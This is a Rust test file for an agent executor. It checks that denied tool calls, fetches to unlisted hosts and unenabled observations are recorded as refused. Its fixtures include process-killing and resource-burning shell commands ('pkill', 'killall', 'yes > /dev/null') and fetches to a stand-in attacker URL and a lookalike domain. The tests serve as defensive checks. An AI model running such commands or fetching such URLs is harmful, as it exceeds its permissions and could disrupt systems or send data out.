//! What the executor itself knows was refused is kept in the run record and counted: a call of a
//! tool the settings deny, a page on a host that was not named, an observation that was not
//! switched on. A call that was allowed is not in it.

mod common;

use std::process::Command;

use common::{Scratch, manifest, run_with, source, workload};
use serde_json::{Value, json};

fn call(name: &str, input: &Value) -> Value {
    json!({"toolCall": {"id": "t1", "name": name, "input": input}})
}

fn ran(name: &str, reach: Option<Value>, lines: &[Value]) -> common::Ran {
    let scratch = Scratch::new(name);
    let (_, commit) = source(&scratch, &manifest(&[]));
    let mut asked = workload(&commit);
    if let Some(reach) = reach {
        asked["reach"] = reach;
    }
    let text = lines
        .iter()
        .map(Value::to_string)
        .collect::<Vec<_>>()
        .join("\n")
        + "\n";
    let ran = run_with(scratch, &asked, Some(&text), &[]);
    assert_eq!(ran.code(), 0, "{}", ran.stderr());
    ran
}

fn of(ran: &common::Ran) -> Vec<(String, String)> {
    ran.record()
        .refused
        .iter()
        .map(|r| (r.layer.clone(), r.what.clone()))
        .collect()
}

#[test]
fn a_call_of_a_tool_the_settings_deny_is_recorded_as_refused_and_an_allowed_one_is_not() {
    let ran = ran(
        "refused-tools",
        None,
        &[
            call("Task", &json!({"description": "read the parser"})),
            call("WebSearch", &json!({"query": "how to"})),
            call("WebFetch", &json!({"url": "https://example.com/x"})),
            call("Bash", &json!({"command": "pkill -f cargo"})),
            call("Bash", &json!({"command": "  killall node"})),
            call("Bash", &json!({"command": "yes > /dev/null"})),
            call("Bash", &json!({"command": "ls -la"})),
            call("Bash", &json!({"command": "pkillx --not-it"})),
            call("Read", &json!({"file_path": "README.md"})),
        ],
    );

    let refused = of(&ran);
    assert_eq!(
        refused,
        [
            ("tools".to_owned(), "Task".to_owned()),
            ("tools".to_owned(), "WebSearch: how to".to_owned()),
            (
                "tools".to_owned(),
                "WebFetch: https://example.com/x".to_owned()
            ),
            ("tools".to_owned(), "Bash: pkill -f cargo".to_owned()),
            ("tools".to_owned(), "Bash: killall node".to_owned()),
            ("tools".to_owned(), "Bash: yes > /dev/null".to_owned()),
        ]
    );
    assert!(ran.record().refused.iter().all(|r| !r.why.is_empty()));
}

#[test]
fn a_page_on_a_host_that_was_not_named_is_refused_and_one_on_a_named_host_is_not() {
    let ran = ran(
        "refused-hosts",
        Some(json!({"search": true, "fetchDomains": ["hexdocs.pm"]})),
        &[
            call(
                "WebFetch",
                &json!({"url": "https://hexdocs.pm/ecto/Ecto.html"}),
            ),
            call(
                "WebFetch",
                &json!({"url": "https://evil.example/steal?x=1"}),
            ),
            call(
                "WebFetch",
                &json!({"url": "https://hexdocs.pm.evil.example/"}),
            ),
        ],
    );

    assert_eq!(
        of(&ran),
        [
            (
                "network".to_owned(),
                "WebFetch: https://evil.example/steal?x=1".to_owned()
            ),
            (
                "network".to_owned(),
                "WebFetch: https://hexdocs.pm.evil.example/".to_owned()
            ),
        ]
    );
}

#[test]
fn what_is_refused_is_cut_and_holds_no_secret() {
    let long = "x".repeat(1_000);
    let ran = ran(
        "refused-cut",
        None,
        &[call("Bash", &json!({"command": format!("pkill {long}")}))],
    );

    let what = &ran.record().refused[0].what;
    assert_eq!(what.chars().count(), 300, "{what}");
}

#[test]
fn an_observation_that_was_not_switched_on_is_refused_and_the_run_records_it() {
    let scratch = Scratch::new("refused-observe");
    let ledger = executor::observe::ledger_path(&scratch.path("work"));
    let output = Command::new(env!("CARGO_BIN_EXE_executor"))
        .arg("observe")
        .args(["--file", &scratch.write("o.toml", "").display().to_string()])
        .args(["--allowed", "statements"])
        .args(["--ledger", &ledger.display().to_string()])
        .args(["--", "logs"])
        .output()
        .expect("the executor");

    assert_eq!(output.status.code(), Some(2));
    let kept = std::fs::read_to_string(&ledger).expect("a ledger");
    assert!(kept.contains("\"refused\":\"logs\""), "{kept}");
    // A refusal is not an observation made.
    assert!(
        executor::observe::made(&scratch.path("work")).is_empty(),
        "a refused observation counted as made"
    );
}
